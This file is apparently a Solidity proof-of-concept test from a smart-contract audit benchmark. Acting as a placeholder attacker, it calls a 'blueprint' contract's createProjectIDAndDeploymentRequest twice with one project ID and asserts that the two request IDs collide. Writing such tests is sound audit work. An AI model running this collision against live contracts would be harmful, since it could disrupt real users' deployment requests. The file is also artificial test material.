// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xBEEF);
        _attacker(user);

        bytes32 pid = bytes32(uint256(1));
        string memory prop1 = "proposal1";
        string memory url1 = "url1";
        string memory prop2 = "proposal2";
        string memory url2 = "url2";

        vm.startPrank(user);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid, prop1, url1);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSelector(blueprint.createProjectIDAndDeploymentRequest.selector, pid, prop2, url2)
        );
        vm.stopPrank();

        assertTrue(ok, "second deployment request reverted");
        bytes32 req2 = abi.decode(ret, (bytes32));
        assertEq(req1, req2, "requestIDs did not collide");
    }
}
